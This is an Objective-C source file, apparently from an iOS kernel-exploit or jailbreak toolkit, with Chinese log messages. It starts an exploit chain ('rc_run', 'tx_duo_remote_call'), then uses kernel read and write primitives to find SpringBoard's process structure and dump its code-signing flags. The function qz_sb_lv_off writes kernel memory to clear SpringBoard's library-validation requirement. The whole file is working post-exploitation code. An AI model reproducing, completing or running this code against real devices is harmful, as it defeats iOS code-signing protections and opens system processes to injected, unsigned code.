#import <Foundation/Foundation.h>
#import "remotecall.h"
#import "rc_compat.h"
#import "demo_target.h"
#import "bulk_session_lease.h"
#import "duo_milestone.h"
#import "duo_worker_io.h"
#import "krw.h"
#import "libkrw.h"

static int qz_duo_run(void) {
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });
    RCDuoWorkerIO io;
    memset(&io, 0, sizeof(io));
    io.fd = -1;
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && tx_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached) {
        passed = tx_duo_remote_call(^(NSInteger stage) {
            printf("[rcx] stage=%ld\n", (long)stage);
            fflush(stdout);
        }, ^(NSString *line) {
            printf("[rcx] %s\n", line.UTF8String);
            fflush(stdout);
        }, &error);
    }
    if (attached) tx_duo_detach_worker_io();
    if (io.fd >= 0 && !tx_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        printf("[rcx] duo 失败: %s\n", error ? error.localizedDescription.UTF8String : "?");
        fflush(stdout);
    }
    return passed ? 0 : -12;
}

int qz_term_overlay_run(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[rcx] 布局解析失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    printf("[rcx] 布局 OK: target=%lu va_bits=%u pid_hash=0x%llx lockRet=0x%llx spill=%d excAction=%u\n",
           (unsigned long)L->target, L->kernel_va_bits,
           (unsigned long long)L->pid_hash_descriptor,
           (unsigned long long)L->tro_lock_return,
           L->tro_spill_from_fp, L->exception_action_size);
    fflush(stdout);
    if (L->target == RCDemoTargetDuo) {
        printf("[rcx] 走 Duo(42-bit) 路线\n");
        fflush(stdout);
        return qz_duo_run();
    }
    if (!rc_compat_init()) { printf("[rcx] rc_compat_init 失败\n"); fflush(stdout); return -10; }
    if (!RCBulkSessionBegin(&e)) {
        printf("[rcx] bulk session begin 失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -11;
    }
    int st = rc_run(^(NSInteger stage) {
        printf("[rcx] stage=%ld\n", (long)stage);
        fflush(stdout);
    });
    RCBulkSessionEnd(&e);
    printf("[rcx] rc_run 返回 %d\n", st);
    fflush(stdout);
    return st;
}

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);

int qz_sb_probe(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[probe] 布局失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    pid_t sb = RCDemoPIDForName("SpringBoard");
    printf("[probe] SpringBoard pid=%d\n", sb);
    fflush(stdout);
    uint64_t proc = 0;
    if (sb <= 0 || !RCDemoResolveProcByPID(sb, &proc, &e)) {
        printf("[probe] 解析 proc 失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -10;
    }
    uint64_t ro = 0;
    tx_kreadbuf(proc + L->proc_ro, &ro, 8);
    printf("[probe] proc=0x%llx proc_ro=0x%llx\n", (unsigned long long)proc, (unsigned long long)ro);
    uint32_t selfcs = 0;
    int cr = csops(getpid(), 0, &selfcs, 4);
    printf("[probe] self csops=%d cs=0x%08x\n", cr, selfcs);
    uint32_t w[64];
    memset(w, 0, sizeof(w));
    tx_kreadbuf(ro, w, sizeof(w));
    for (int i = 0; i < 64; ++i) {
        printf("[probe] ro+0x%02x = 0x%08x%s\n", i * 4, w[i],
               (w[i] & 0x04000000u) ? "  <== CS_PLATFORM_BINARY" : "");
    }
    fflush(stdout);
    return 0;
}

int qz_sb_lv_off(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) { printf("[lvoff] 布局失败\n"); return -9; }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    pid_t sb = RCDemoPIDForName("SpringBoard");
    uint64_t proc = 0;
    if (sb <= 0 || !RCDemoResolveProcByPID(sb, &proc, &e)) { printf("[lvoff] SB proc 失败\n"); return -10; }
    uint64_t ro = 0;
    tx_kreadbuf(proc + L->proc_ro, &ro, 8);
    uint64_t v = 0;
    tx_kreadbuf(ro + 0x24, &v, 8);
    printf("[lvoff] sb proc=0x%llx ro=0x%llx csflags=0x%08x REQUIRE_LV=%d\n",
           (unsigned long long)proc, (unsigned long long)ro, (uint32_t)v,
           ((uint32_t)v >> 13) & 1);
    fflush(stdout);
    if (!((uint32_t)v & 0x2000u)) { printf("[lvoff] 没有 REQUIRE_LV，无需改\n"); return 0; }
    uint64_t nv = v & ~0x2000ULL;
    int w = kwrite64_exact(ro + 0x24, nv);
    uint64_t chk = 0;
    tx_kreadbuf(ro + 0x24, &chk, 8);
    printf("[lvoff] write rc=%d want=0x%08x readback=0x%08x %s\n", w, (uint32_t)nv,
           (uint32_t)chk, (chk == nv) ? "OK" : "FAIL");
    fflush(stdout);
    return (chk == nv) ? 0 : -11;
}
